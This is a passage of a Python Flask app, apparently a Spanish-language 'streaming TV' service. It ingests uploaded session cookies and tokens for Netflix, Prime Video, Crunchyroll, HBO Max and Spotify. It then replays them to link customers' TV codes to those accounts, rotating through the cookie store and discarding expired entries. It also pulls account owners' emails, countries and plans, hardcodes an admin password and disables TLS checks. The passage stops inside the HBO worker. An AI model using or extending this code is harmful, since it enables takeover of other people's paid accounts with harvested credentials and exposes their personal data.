import base64
import io
import json
import os
import random
import re
import string
import threading
import urllib.parse
import uuid
import zipfile
from datetime import datetime
from typing import Dict, List, Optional, Tuple
from urllib.parse import parse_qs, urlparse

import cloudscraper
import pytz
import requests
from flask import Flask, jsonify, render_template, request, send_file, session
from urllib3.exceptions import InsecureRequestWarning

requests.packages.urllib3.disable_warnings(category=InsecureRequestWarning)

app = Flask(__name__)
app.secret_key = os.environ.get(
    "SECRET_KEY", "yukaro_streaming_tv_secret_key_change_if_needed"
)

# ================= CONFIGURACIÓN =================
ADMIN_PASSWORD = os.environ.get("ADMIN_PASSWORD", "Yukaro1000")
VAULT_DIR = "vault"
REQUEST_TIMEOUT = 20
PRIME_TIMEOUT = 30
AMZ_CBL_URL = "https://www.amazon.com/a/code"

SERVICE_META = {
    "nf": {"label": "Netflix", "example": "12345678"},
    "pv": {"label": "Prime Video", "example": "ABC123"},
    "cr": {"label": "Crunchyroll", "example": "ABC123"},
    "hbo": {"label": "HBO Max", "example": "123456"},
    "sp": {"label": "Spotify", "example": "CODIGO"},
}

MOBILE_UA = (
    "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 "
    "(KHTML, like Gecko) Chrome/137.0.0.0 Mobile Safari/537.36"
)
DESKTOP_UA = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
    "(KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36"
)
PV_BROWSER_UA = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
    "(KHTML, like Gecko) Chrome/128.0.0.0 Safari/537.36"
)
PV_DEF_HDRS = {
    "User-Agent": PV_BROWSER_UA,
    "Accept-Language": "en-US,en;q=0.9",
    "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
}

NETFLIX_COOKIE_KEYS = ("NetflixId", "SecureNetflixId", "nfvdid")
SPOTIFY_COOKIE_KEYS = ("sp_dc", "sp_key", "sp_t", "sp_landing", "sp_ab")
PRIME_REQUIRED_COOKIES = ("at-main", "at-main-av", "session-token")
PRIME_SESSION_KEYS = ("session-token", "sessionId", "session-id", "at-main", "at-main-av")

HBO_ENDPOINTS = {
    "amer": {
        "validate": "https://default.any-amer.prd.api.hbomax.com/authentication/linkDevice/validate",
        "connect": "https://default.any-amer.prd.api.hbomax.com/authentication/linkDevice/connect",
        "me": "https://default.beam-amer.prd.api.hbomax.com/users/me",
    },
    "emea": {
        "validate": "https://default.any-emea.prd.api.hbomax.com/authentication/linkDevice/validate",
        "connect": "https://default.any-emea.prd.api.hbomax.com/authentication/linkDevice/connect",
        "me": "https://default.beam-emea.prd.api.hbomax.com/users/me",
    },
    "latam": {
        "validate": "https://default.any-latam.prd.api.hbomax.com/authentication/linkDevice/validate",
        "connect": "https://default.any-latam.prd.api.hbomax.com/authentication/linkDevice/connect",
        "me": "https://default.beam-latam.prd.api.hbomax.com/users/me",
    },
    "apac": {
        "validate": "https://default.any-apac.prd.api.hbomax.com/authentication/linkDevice/validate",
        "connect": "https://default.any-apac.prd.api.hbomax.com/authentication/linkDevice/connect",
        "me": "https://default.beam-apac.prd.api.hbomax.com/users/me",
    },
}

HBO_COUNTRIES = {
    "TR": "Turkey", "US": "United States", "IN": "India", "GB": "United Kingdom",
    "FR": "France", "DE": "Germany", "ES": "Spain", "IT": "Italy",
    "BR": "Brazil", "MX": "Mexico", "AR": "Argentina", "CA": "Canada",
    "AU": "Australia", "JP": "Japan", "KR": "South Korea", "TH": "Thailand", "PL": "Poland",
}

CR_COUNTRIES = {
    "AR": "Argentina", "BR": "Brazil", "CA": "Canada", "CL": "Chile",
    "CO": "Colombia", "DE": "Germany", "ES": "Spain", "FR": "France",
    "GB": "United Kingdom", "IN": "India", "JP": "Japan", "MX": "Mexico",
    "PE": "Peru", "US": "United States",
}

PV_COUNTRIES = {
    "AR": "Argentina", "AU": "Australia", "BR": "Brazil", "CA": "Canada",
    "CL": "Chile", "CO": "Colombia", "DE": "Germany", "ES": "Spain",
    "FR": "France", "GB": "United Kingdom", "IN": "India", "IT": "Italy",
    "JP": "Japan", "KR": "South Korea", "MX": "Mexico", "PE": "Peru",
    "PL": "Poland", "TH": "Thailand", "TR": "Turkey", "US": "United States",
}

io_lock = threading.Lock()
stats_lock = threading.Lock()

stats = {
    "total_attempts": 0,
    "successful": 0,
    "failed": 0,
    "dead_burned": 0,
    "started_at": datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
}


def ensure_dirs():
    os.makedirs(VAULT_DIR, exist_ok=True)


def list_cookie_files(folder: str = VAULT_DIR, service: Optional[str] = None) -> List[str]:
    if not os.path.exists(folder):
        return []
    prefix = f"{service.lower()}_" if service else None
    files = []
    for f in sorted(os.listdir(folder)):
        full = os.path.join(folder, f)
        if not os.path.isfile(full):
            continue
        if not f.lower().endswith((".txt", ".json", ".lce", ".cookie")):
            continue
        if prefix and not f.lower().startswith(prefix):
            continue
        files.append(f)
    return files


def count_global_cookies(service: Optional[str] = None) -> int:
    return len(list_cookie_files(VAULT_DIR, service=service))


def remove_global_cookie(filename: str) -> bool:
    safe_name = os.path.basename(filename)
    with io_lock:
        path = os.path.join(VAULT_DIR, safe_name)
        try:
            if os.path.exists(path):
                os.remove(path)
                return True
        except Exception:
            pass
    return False


def clear_platform_cookies(service: str) -> int:
    files = list_cookie_files(VAULT_DIR, service=service)
    deleted = 0
    for fname in files:
        if remove_global_cookie(fname):
            deleted += 1
    return deleted


def get_candidate_files(service: Optional[str] = None):
    global_items = [("global", f, os.path.join(VAULT_DIR, f)) for f in list_cookie_files(VAULT_DIR)]
    if service:
        prefix = f"{service}_"
        prio = [x for x in global_items if x[1].lower().startswith(prefix)]
        random.shuffle(prio)
        return prio
    random.shuffle(global_items)
    return global_items


def decode_jwt(token: str) -> Optional[Dict]:
    try:
        parts = token.split(".")
        if len(parts) >= 2:
            payload = parts[1] + "=" * (4 - len(parts[1]) % 4)
            return json.loads(base64.b64decode(payload))
    except Exception:
        pass
    return None


def parse_netflix_cookies(text: str) -> Dict[str, str]:
    out = {}
    for line in text.splitlines():
        if "netflix.com" in line.lower():
            parts = line.split("\t") if "\t" in line else line.split()
            if len(parts) >= 7 and parts[5] in NETFLIX_COOKIE_KEYS:
                out[parts[5]] = parts[6]
    try:
        data = json.loads(text)
        items = data if isinstance(data, list) else [data]
        for item in items:
            if isinstance(item, dict) and item.get("name") in NETFLIX_COOKIE_KEYS:
                out[item["name"]] = urllib.parse.unquote(str(item["value"]))
    except Exception:
        pass
    for key in NETFLIX_COOKIE_KEYS:
        if key not in out:
            m = re.search(rf"{key}[:=]\s?([^\s;,\n]+)", text, re.IGNORECASE)
            if m:
                out[key] = urllib.parse.unquote(m.group(1))
    return out


def parse_crunchyroll_cookies(text: str, filename: str = "") -> Dict[str, str]:
    cookies = {}
    for line in text.splitlines():
        line = line.strip()
        if not line or line.startswith("#") or line.startswith("//"):
            continue
        if line.startswith("#HttpOnly_"):
            line = line[10:]
        if "\t" in line:
            parts = line.split("\t")
            if len(parts) >= 7:
                cookies[parts[5].strip()] = parts[6].strip()
            elif len(parts) >= 2:
                cookies[parts[0].strip()] = parts[1].strip()
        elif "=" in line and not line.startswith("{"):
            k, v = line.split("=", 1)
            if k.strip() and v.strip():
                cookies[k.strip()] = v.strip()

    for pat in (
        r'etp_rt[=\s]+([a-f0-9-]{36})',
        r'etp_rt["\']?\s*:\s*["\']([^"\']+)',
        r'rt_id["\']?\s*:\s*["\']([^"\']+)',
        r'etp_rt\s+([a-f0-9-]+)',
    ):
        m = re.search(pat, text, re.IGNORECASE)
        if m and len(m.group(1).strip()) >= 20:
            cookies["etp_rt"] = m.group(1).strip()
            break

    jwt_match = re.search(r'etp_jwt[=\s"\':]+(eyJ[A-Za-z0-9_\-\.]+)', text, re.IGNORECASE)
    if jwt_match:
        jwt_val = jwt_match.group(1).strip()
        decoded = decode_jwt(jwt_val)
        if isinstance(decoded, dict):
            if decoded.get("rt_id"):
                cookies["etp_rt"] = decoded["rt_id"]
            if decoded.get("anonymous_id"):
                cookies["ajs_anonymous_id"] = decoded["anonymous_id"]

    if "etp_rt" not in cookies:
        uuid_match = re.search(
            r"\b([a-f0-9]{8}-[a-f0-9]{4}-[a-f0-9]{4}-[a-f0-9]{4}-[a-f0-9]{12})\b",
            filename + "\n" + text,
            re.IGNORECASE,
        )
        if uuid_match:
            cookies["etp_rt"] = uuid_match.group(1)

    return cookies


def extract_hbo_st_token(content: str) -> Optional[str]:
    for pat in (r"^st:\s*(eyJ[A-Za-z0-9_\-\.]+)", r"st=([^;\s]+)", r"(eyJ[A-Za-z0-9_\-\.]+)"):
        flags = re.MULTILINE if pat.startswith("^") else 0
        m = re.search(pat, content, flags)
        if m:
            tok = m.group(1).strip()
            if len(tok.split(".")) == 3:
                return tok
    return None


def parse_spotify_data(text: str) -> Dict[str, str]:
    out: Dict[str, str] = {}
    for line in text.splitlines():
        line = line.strip()
        if not line or line.startswith("#"):
            continue
        parts = line.split("\t") if "\t" in line else line.split()
        if len(parts) >= 7 and parts[5] in SPOTIFY_COOKIE_KEYS:
            out[parts[5]] = urllib.parse.unquote(parts[6])
    try:
        data = json.loads(text)
        items = data if isinstance(data, list) else [data]
        for item in items:
            if isinstance(item, dict):
                name = item.get("name")
                if name in SPOTIFY_COOKIE_KEYS and item.get("value"):
                    out[name] = urllib.parse.unquote(str(item["value"]))
                for tok_key in ("access_token", "refresh_token", "sp_dc"):
                    if item.get(tok_key):
                        out[tok_key] = str(item[tok_key]).strip()
    except Exception:
        pass
    for key in (*SPOTIFY_COOKIE_KEYS, "access_token", "refresh_token"):
        if key not in out:
            m = re.search(rf"{key}[\"'\s:=]+([^\s;,'\"\n]+)", text, re.IGNORECASE)
            if m:
                out[key] = urllib.parse.unquote(m.group(1).strip())
    return out


def normalize_to_netscape_prime(raw_input: str) -> str:
    if not raw_input:
        return ""
    s = raw_input.strip()
    if s.startswith("[") and s.endswith("]"):
        try:
            arr = json.loads(s)
            lines = ["# Netscape HTTP Cookie File"]
            for c in arr:
                dom = c.get("domain", ".amazon.com")
                pfx = "#HttpOnly_" if c.get("httpOnly") and not dom.startswith("#HttpOnly_") else ""
                lines.append(
                    f"{pfx}{dom}\tTRUE\t{c.get('path', '/')}\t"
                    f"{'TRUE' if c.get('secure') else 'FALSE'}\t{int(c.get('expirationDate', 0))}\t"
                    f"{c.get('name', '')}\t{c.get('value', '')}"
                )
            return "\n".join(lines)
        except Exception:
            pass
    if "=" in s and "\t" not in s:
        return "# Netscape HTTP Cookie File\n" + "\n".join(
            f".amazon.com\tTRUE\t/\tFALSE\t0\t{p.split('=', 1)[0].strip()}\t{p.split('=', 1)[1].strip()}"
            for p in s.split(";")
            if "=" in p
        )
    ck_lines = ["# Netscape HTTP Cookie File"]
    for line in s.splitlines():
        line = line.strip()
        if not line or (line.startswith("#") and not line.startswith("#HttpOnly_")):
            continue
        p = line.split("\t")
        if len(p) >= 7 and p[5].strip():
            ck_lines.append(line)
    return "\n".join(ck_lines) if len(ck_lines) > 1 else s


def parse_prime_cookies(raw_cookie_text: str) -> Dict[str, str]:
    normalized = normalize_to_netscape_prime(raw_cookie_text)
    ck: Dict[str, str] = {}
    for line in (normalized or "").splitlines():
        line = line.strip()
        if not line or (line.startswith("#") and not line.startswith("#HttpOnly_")):
            continue
        p = line.split("\t")
        if len(p) >= 7 and p[5].strip():
            ck[p[5].strip()] = "\t".join(p[6:]).strip().strip('"')
    return ck


def build_amazon_cookie_header(cookies_dict: Dict[str, str]) -> str:
    pairs = []
    for k, v in cookies_dict.items():
        ak = re.sub(r"-main-av$", "-main", k)
        pairs.extend([f"{ak}={v}"] + ([f"{k}={v}"] if ak != k else []))
    return "; ".join(pairs)


def build_prime_cookie_header(cookies_dict: Dict[str, str]) -> str:
    return "; ".join(f"{k}={v}" for k, v in cookies_dict.items())


def is_valid_cookie_for_service(service: str, content: str, filename: str = "") -> bool:
    if service == "nf":
        return "NetflixId" in parse_netflix_cookies(content)
    if service == "cr":
        return bool(parse_crunchyroll_cookies(content, filename).get("etp_rt"))
    if service == "hbo":
        tok = extract_hbo_st_token(content)
        if not tok:
            return False
        decoded = decode_jwt(tok) or {}
        exp = decoded.get("exp", 0)
        return not (exp and datetime.fromtimestamp(exp) < datetime.now())
    if service == "sp":
        sp = parse_spotify_data(content)
        return bool(sp.get("sp_dc") or sp.get("access_token") or sp.get("refresh_token"))
    if service == "pv":
        jar = parse_prime_cookies(content)
        return any(k in jar for k in PRIME_SESSION_KEYS)
    return False


def save_single_cookie_entry(service_code: str, base_name: str, content: str) -> bool:
    if not is_valid_cookie_for_service(service_code, content, base_name):
        return False
    safe = re.sub(r'[<>:"/\\|?*]', "_", base_name)
    suffix = "".join(random.choices(string.ascii_uppercase + string.digits, k=6))
    root, ext = os.path.splitext(safe)
    out_path = os.path.join(VAULT_DIR, f"{service_code}_{root}_{suffix}{ext or '.txt'}")
    with io_lock:
        with open(out_path, "w", encoding="utf-8") as f:
            f.write(content)
    return True


def ingest_bytes_into_global_vault(raw_bytes: bytes, filename: str, service_code: str) -> Tuple[int, int]:
    added = 0
    skipped = 0
    lower_name = (filename or "").lower()

    if lower_name.endswith(".zip"):
        with zipfile.ZipFile(io.BytesIO(raw_bytes), "r") as zf:
            names = [
                n for n in zf.namelist()
                if not n.endswith("/") and not n.startswith("__MACOSX")
                and not os.path.basename(n).startswith(".")
                and n.lower().endswith((".txt", ".json", ".lce", ".cookie"))
            ]
            random.shuffle(names)
            for name in names:
                try:
                    content = zf.read(name).decode("utf-8", errors="ignore")
                    if save_single_cookie_entry(service_code, os.path.basename(name), content):
                        added += 1
                    else:
                        skipped += 1
                except Exception:
                    skipped += 1
    else:
        try:
            content = raw_bytes.decode("utf-8", errors="ignore")
            if save_single_cookie_entry(service_code, filename or "cookie.txt", content):
                added = 1
            else:
                skipped = 1
        except Exception:
            skipped = 1

    return added, skipped


def build_platform_zip(service_code: str) -> Optional[bytes]:
    files = list_cookie_files(VAULT_DIR, service=service_code)
    if not files:
        return None
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        for fname in files:
            fpath = os.path.join(VAULT_DIR, fname)
            if os.path.isfile(fpath):
                zf.write(fpath, arcname=fname)
    buf.seek(0)
    return buf.read()


# ================= WORKERS DE ACTIVACIÓN =================
def _unescape(t: str) -> str:
    return t.replace(r"\x2B", "+").replace(r"\x2F", "/").replace(r"\x3D", "=").replace(r"\/", "/")


def _find_netflix_tokens(html: str, *names):
    pats = []
    for n in names:
        pats.append(re.compile(rf'"{n}"\s*:\s*"([^"]+)"'))
        pats.append(re.compile(rf'\\"{n}\\"\s*:\s*\\"([^"\\]+)\\"'))
    hits = []
    for pat in pats:
        for m in pat.finditer(html):
            hits.append((m.group(1), m.start()))
    hits.sort(key=lambda x: x[1])
    return hits


def _between(text: str, left: str, right: str) -> str:
    i = text.find(left)
    if i == -1:
        return ""
    i += len(left)
    j = text.find(right, i)
    return text[i:j] if j != -1 else ""


def activate_netflix_worker(code: str) -> dict:
    candidates = get_candidate_files(service="nf")
    if not candidates:
        return {"success": False, "error": "Sin cookies disponibles de Netflix.", "dead_burned": 0}
    dead_burned = 0
    for _, fname, fpath in candidates:
        try:
            content = open(fpath, "r", encoding="utf-8", errors="ignore").read()
        except Exception:
            continue
        cookies = parse_netflix_cookies(content)
        if "NetflixId" not in cookies:
            if remove_global_cookie(fname):
                dead_burned += 1
            continue
        sess = requests.Session()
        sess.headers.update({"user-agent": MOBILE_UA, "accept-language": "en-US,en;q=0.9"})
        for k, v in cookies.items():
            if k in NETFLIX_COOKIE_KEYS:
                sess.cookies.set(k, v, domain=".netflix.com")
        try:
            r_browse = sess.get("https://www.netflix.com/browse", allow_redirects=True, timeout=REQUEST_TIMEOUT)
            if r_browse.status_code >= 400 or "/login" in r_browse.url or "clearcookies" in r_browse.url:
                if remove_global_cookie(fname):
                    dead_burned += 1
                continue
            r_tv2 = sess.get("https://www.netflix.com/tv2", headers={"upgrade-insecure-requests": "1"}, timeout=REQUEST_TIMEOUT)
            if r_tv2.status_code != 200:
                continue
            u_hits = _find_netflix_tokens(r_tv2.text, "requestScreenUpdate_serverScreenUpdate", "serverScreenUpdate")
            s_hits = _find_netflix_tokens(r_tv2.text, "serverState")
            if not u_hits or not s_hits:
                continue
            u_val, u_pos = u_hits[0]
            s_val, _ = min(s_hits, key=lambda x: abs(x[1] - u_pos))
            ssu, ss = _unescape(u_val), _unescape(s_val)
            ref = f"https://www.netflix.com/tv2?serverState={ss}"
            payload = {
                "operationName": "CLCSScreenUpdate",
                "variables": {
                    "format": "HTML", "imageFormat": "PNG", "locale": "en-US",
                    "serverScreenUpdate": ssu, "serverState": ss,
                    "inputFields": [{"name": "rendezvousCode", "value": {"stringValue": code}}],
                },
                "extensions": {"persistedQuery": {"id": "62465a62-45fa-4b41-ab09-8e377c3e4f01", "version": 102}},
            }
            hdrs = {
                "accept": "*/*", "content-type": "application/json",
                "origin": "https://www.netflix.com", "referer": ref,
                "x-netflix.context.app-version": "vdb1dbfa6", "x-netflix.context.form-factor": "phone",
                "x-netflix.context.operation-name": "CLCSScreenUpdate",
                "x-netflix.request.attempt": "1", "x-netflix.request.clcs.bucket": "high",
                "x-netflix.request.client.context": json.dumps({"appView": "rendezvousCodeEntry", "action": "Submitted", "appstate": "foreground"}),
                "x-netflix.request.id": uuid.uuid4().hex,
                "x-netflix.request.originating.url": ref, "x-netflix.request.toplevel.uuid": str(uuid.uuid4()),
            }
            r_gql = sess.post("https://www.netflix.com/graphql", headers=hdrs, data=json.dumps(payload), timeout=REQUEST_TIMEOUT)
            body = r_gql.json() if r_gql.text else {}
            res = ((body.get("data") or {}).get("result")) or {}
            sv = ((res.get("screen") or {}).get("loggingViewName") or "").lower()
            tn = (res.get("__typename") or "").lower()
            if "approved" in sv or "success" in sv or "screenupdateeffect" in tn:
                try:
                    sess.get("https://www.netflix.com/loginlinksuccess", timeout=REQUEST_TIMEOUT)
                except Exception:
                    pass
                remove_global_cookie(fname)
                return {"success": True, "service": "Netflix", "dead_burned": dead_burned}
            if sv == "rendezvouscodeentry":
                return {"success": False, "error": "Código de TV inválido o vencido.", "dead_burned": dead_burned}
            return {"success": False, "error": f"Respuesta inesperada ({res.get('status')})", "dead_burned": dead_burned}
        except Exception:
            continue
    return {"success": False, "error": "No quedaron cookies vivas para Netflix.", "dead_burned": dead_burned}


def activate_prime_worker(code: str) -> dict:
    candidates = get_candidate_files(service="pv")
    if not candidates:
        return {"success": False, "error": "Sin cookies disponibles de Prime Video.", "dead_burned": 0}
    code = re.sub(r"[^A-Za-z0-9]", "", code or "").upper()
    if len(code) != 6:
        return {"success": False, "error": "Código inválido. Debe tener 6 caracteres.", "dead_burned": 0}
    dead_burned = 0
    for _, fname, fpath in candidates:
        try:
            content = open(fpath, "r", encoding="utf-8", errors="ignore").read()
        except Exception:
            continue
        jar = parse_prime_cookies(content)
        if not any(k in jar for k in PRIME_REQUIRED_COOKIES):
            if remove_global_cookie(fname):
                dead_burned += 1
            continue
        try:
            s = requests.Session()
            ck_hdr = build_amazon_cookie_header(jar)
            hdrs = {**PV_DEF_HDRS, "Cookie": ck_hdr}
            r = s.get(AMZ_CBL_URL, headers=hdrs, allow_redirects=False, timeout=PRIME_TIMEOUT, verify=False)
            if r.status_code != 200 or ("cbl-input-code-form" not in r.text and "cbl-registration-field" not in r.text):
                if remove_global_cookie(fname):
                    dead_burned += 1
                continue
            csrf_m = re.search(r"name=['\"]csrfToken['\"][^>]*value=['\"]([^'\"]+)['\"]", r.text, re.I)
            if not csrf_m:
                continue
            lang_m = re.search(r"name=['\"]language['\"][^>]*value=['\"]([^'\"]+)['\"]", r.text, re.I)
            for k, v in s.cookies.get_dict().items():
                ck_hdr += f"; {k}={v}"
            post_hdrs = {**hdrs, "Cookie": ck_hdr, "Content-Type": "application/x-www-form-urlencoded", "Origin": "https://www.amazon.com", "Referer": AMZ_CBL_URL}
            pr = s.post(AMZ_CBL_URL, data={"csrfToken": csrf_m.group(1), "cbl-code": code, "language": lang_m.group(1) if lang_m else "en_US"}, headers=post_hdrs, allow_redirects=False, timeout=PRIME_TIMEOUT, verify=False)
            loc = pr.headers.get("Location", "")
            st = parse_qs(urlparse(loc).query).get("cbl-status", [""])[0]
            if any(k in loc or k in st for k in ("success", "successfully_authorized")):
                remove_global_cookie(fname)
                return {"success": True, "service": "Prime Video", "device": "Smart TV", "dead_burned": dead_burned}
            if "/a/code/info" in loc:
                ir = s.get(loc if loc.startswith("http") else f"https://www.amazon.com{loc}", headers=hdrs, timeout=PRIME_TIMEOUT, verify=False)
                dev_m = re.search(r'<div class="a-column a-span9 a-span-last">\s*([^<]+)\s*</div>', ir.text, re.I)
                app_csrf = (re.search(r'name=[\'"]csrfToken[\'"]\s+value=[\'"]([^\'"]+)[\'"]', ir.text, re.I) or csrf_m).group(1)
                ar = s.post("https://www.amazon.com/a/code/info/approve", data={"cbl-code": code, "csrfToken": app_csrf}, headers={**post_hdrs, "Referer": loc}, allow_redirects=False, timeout=PRIME_TIMEOUT, verify=False)
                aloc = ar.headers.get("Location", "")
                if "success" in aloc or ar.status_code == 200:
                    remove_global_cookie(fname)
                    return {"success": True, "service": "Prime Video", "device": dev_m.group(1).strip() if dev_m else "Smart TV", "dead_burned": dead_burned}
            if "invalid_code" in st or "invalid_code" in loc or "already_authorized" in st:
                return {"success": False, "error": "Código de TV inválido, vencido o ya utilizado.", "dead_burned": dead_burned}
            if remove_global_cookie(fname):
                dead_burned += 1
        except Exception:
            continue
    return {"success": False, "error": "No quedaron cookies vivas para Prime Video.", "dead_burned": dead_burned}


def activate_crunchyroll_worker(code: str) -> dict:
    candidates = get_candidate_files(service="cr")
    if not candidates:
        return {"success": False, "error": "Sin cookies disponibles de Crunchyroll.", "dead_burned": 0}
    dead_burned = 0
    for _, fname, fpath in candidates:
        try:
            content = open(fpath, "r", encoding="utf-8", errors="ignore").read()
        except Exception:
            continue
        cookies = parse_crunchyroll_cookies(content, fname)
        if not cookies.get("etp_rt"):
            if remove_global_cookie(fname):
                dead_burned += 1
            continue
        scraper = cloudscraper.create_scraper(browser={"browser": "chrome", "platform": "android", "mobile": True})
        try:
            r_tok = scraper.post(
                "https://www.crunchyroll.com/auth/v1/token",
                headers={
                    "User-Agent": MOBILE_UA, "Content-Type": "application/x-www-form-urlencoded",
                    "Authorization": "Basic bm9haWhkZXZtXzZpeWcwYThsMHE6",
                    "Origin": "https://www.crunchyroll.com", "Referer": "https://www.crunchyroll.com/activate",
                    "ETP-Anonymous-Id": cookies.get("ajs_anonymous_id", str(uuid.uuid4())),
                },
                data=f"device_id={uuid.uuid4()}&device_type=Chrome%20on%20Android&grant_type=etp_rt_cookie",
                cookies=cookies, timeout=REQUEST_TIMEOUT,
            )
            if r_tok.status_code != 200:
                if remove_global_cookie(fname):
                    dead_burned += 1
                continue
            access_token = _between(r_tok.text, '"access_token":"', '"')
            profile_id = _between(r_tok.text, '"profile_id":"', '"')
            if not access_token:
                if remove_global_cookie(fname):
                    dead_burned += 1
                continue
            auth_hdr = {"User-Agent": MOBILE_UA, "Authorization": f"Bearer {access_token}"}
            r_acc = scraper.get("https://beta-api.crunchyroll.com/accounts/v1/me", headers=auth_hdr, cookies=cookies, timeout=REQUEST_TIMEOUT)
            email = _between(r_acc.text, '"email":"', '"') or "N/A"
            ext_id = _between(r_acc.text, '"external_id":"', '"')
            country, plan_type, days_left = "Unknown", "PREMIUM", None
            if ext_id:
                r_ben = scraper.get(f"https://beta-api.crunchyroll.com/subs/v1/subscriptions/{ext_id}/benefits", headers=auth_hdr, cookies=cookies, timeout=REQUEST_TIMEOUT)
                cc = _between(r_ben.text, '"subscription_country":"', '"')
                country = CR_COUNTRIES.get(cc, cc or "Unknown")
                streams = _between(r_ben.text, '"benefit":"concurrent_', '"')
                plan_type = {"1": "FAN", "4": "MEGA FAN", "6": "ULTIMATE FAN"}.get(streams, "PREMIUM")
            if profile_id:
                r_ren = scraper.get(f"https://beta-api.crunchyroll.com/subs/v4/accounts/{profile_id}/subscriptions", headers=auth_hdr, cookies=cookies, timeout=REQUEST_TIMEOUT)
                exp_str = _between(r_ren.text, '"nextRenewalDate":"', "T")
                if exp_str:
                    try:
                        exp_dt = datetime.strptime(exp_str, "%Y-%m-%d").replace(tzinfo=pytz.UTC)
                        days_left = max(0, (exp_dt - datetime.now(pytz.UTC)).days)
                    except Exception:
                        pass
            r_act = scraper.post(
                "https://www.crunchyroll.com/auth/v1/device",
                headers={
                    "User-Agent": MOBILE_UA, "Authorization": f"Bearer {access_token}",
                    "Content-Type": "application/json", "Origin": "https://www.crunchyroll.com",
                    "Referer": "https://www.crunchyroll.com/activate", "ETP-Anonymous-Id": str(uuid.uuid4()),
                },
                json={"user_code": code.upper()}, cookies=cookies, timeout=REQUEST_TIMEOUT,
            )
            if r_act.status_code == 200:
                return {"success": True, "service": "Crunchyroll", "email": email, "country": country, "plan": plan_type, "days_left": days_left, "dead_burned": dead_burned}
            return {"success": False, "error": f"Código inválido o vencido ({r_act.status_code}).", "dead_burned": dead_burned}
        except Exception:
            continue
    return {"success": False, "error": "No quedaron cookies vivas para Crunchyroll.", "dead_burned": dead_burned}


def _hbo_device_info_b64() -> str:
    info = {
        "deviceId": str(uuid.uuid4()),
        "deviceName": "Chrome",
        "deviceModel": "Windows",
        "deviceType": "BROWSER",
        "osVersion": "10.0.0",
        "appVersion": "7.4.0",
        "manufacturer": "Google",
        "screenWidth": 1920,
        "screenHeight": 1080,
        "language": "en-US",
        "timezone": "America/New_York",
    }
    return base64.b64encode(json.dumps(info).encode()).decode()


def activate_hbo_worker(code: str) -> dict:
    candidates = get_candidate_files(service="hbo")
    if not candidates:
        return {"success": False, "error": "Sin cookies disponibles de HBO Max.", "dead_burned": 0}
    dead_burned = 0
    for _, fname, fpath in candidates:
        try:
            content = open(fpath, "r", encoding="utf-8", errors="ignore").read()
        except Exception:
            continue
        st_token = extract_hbo_st_token(content)
        if not st_token:
            if remove_global_cookie(fname):
                dead_burned += 1
            continue
        decoded = decode_jwt(st_token) or {}
        exp = decoded.get("exp", 0)
        if exp and datetime.fromtimestamp(exp) < datetime.now():
            if remove_global_cookie(fname):
                dead_burned += 1
            continue
        sub = str(decoded.get("subdivision", "")).lower()
        region = next((r for r in ("amer", "emea", "latam", "apac") if r in sub), "amer")
        endpoints = HBO_ENDPOINTS[region]
        try:
            r_me = requests.get(
                endpoints["me"],
                headers={
                    "accept": "*/*",
                    "accept-language": "en-US,en;q=0.9",
                    "content-type": "application/json",
                    "cookie": f"st={st_token}",
                    "origin": "https://play.hbomax.com",
                    "referer": "https://play.hbomax.com/",
                    "user-agent": DESKTOP_UA,
                    "x-disco-client": "WEB:10:hbomax:7.4.0",
                    "x-disco-params": "realm=bolt,bid=beam,features=ar",
                    "x-device-info": "hbomax/7.4.0 (desktop/desktop; Windows/10; test/test)",
                },
                timeout=REQUEST_TIMEOUT,
            )
            if r_me.status_code in (401, 403):
                if remove_global_cookie(fname):
                    dead_burned += 1
                continue
            if r_me.status_code != 200:
                continue

            attrs = ((r_me.json().get("data") or {}).get("attributes")) or {}
            email = attrs.get("username") or "Unknown"
            if "@" not in email and email != "Unknown":
                email = f"{email}@hbomax.com"
            cc = attrs.get("verifiedHomeTerritory") or "Unknown"
            country = HBO_COUNTRIES.get(cc, cc)

            client_id = f"web_{uuid.uuid4().hex[:16]}"
            link_headers = {
                "accept": "*/*",
                "content-type": "application/json",
                "cookie": f"st={st_token}",
                "origin": "https://auth.hbomax.com",
                "referer": "https://auth.hbomax.com/",
                "user-agent": DESKTOP_UA,
                "x-disco-client": "WEB:10:hbomax:7.4.0",
                "x-disco-params": f"realm=bolt,bid=beam,features=ar,clientId={client_id}",
                "x-disco-device-info": _hbo_device_info_b64(),
                "x-device-info": "hbomax/7.4.0 (desktop/desktop; Windows/10; test/test)",
                "x-wbd-ace": "MjAyNi0wNi0xMVQxOTowNzo1M1p8VVMtQ0F8U0x8MVlOTg==",
                "x-wbd-device-consent": "gpc=0",
                "x-wbd-preferred-language": "en-US,en",
                "x-wbd-time-zone": "America/Argentina/Buenos_Aires",
                "sec-ch-ua": '"Not_A Brand";v="8", "Chromium";v="120", "Google Chrome";v="120"',
                "sec-ch-ua-mobile": "?0",
                "sec-ch-ua-platform": '"Windows"',
                "sec-fetch-dest": "empty",
                "sec-fetch-mode": "cors",
                "sec-fetch-site": "same-site",
            }
            payload = {"linkingCode": code}
            r_val = requests.post(endpoints["validate"], headers=link_headers, json=payload, timeout=REQUEST_TIMEOUT)
            if r_val.status_code in (200, 204):
                r_con = requests.post(endpoints["connect"], headers=link_headers, json=payload, timeout=REQUEST_TIMEOUT)
                if r_con.status_code in (200, 204):
                    remove_global_cookie(fname)
                    return {
                        "success": True,
                        "service": "HBO Max",
                        "email": email,
                        "country": country,
                        "region": region.upper(),
                        "dead_burned": dead_burned,
                    }
                return {
                    "success": False,
                    "error": f"Fallo al conectar (HTTP {r_con.status_code}).",
                    "dead_burned": dead_burned,
                }

            if r_val.status_code == 400:
                try:
                    errs = (r_val.json() or {}).get("errors") or []
                    codes = [e.get("code") for e in errs if isinstance(e, dict)]
                    if "invalid.code" in codes:
                        return {"success": False, "error": "Código inválido.", "dead_burned": dead_burned}
                    if "expired.code" in codes:
                        return {"success": False, "error": "Código vencido.", "dead_burned": dead_burned}
                except Exception:
                    pass

            return {
                "success": False,
                "error": f"No se pudo validar el código (HTTP {r_val.status_code}).",
                "dead_burned": dead_burned,
            }
        except Exception:
            continue
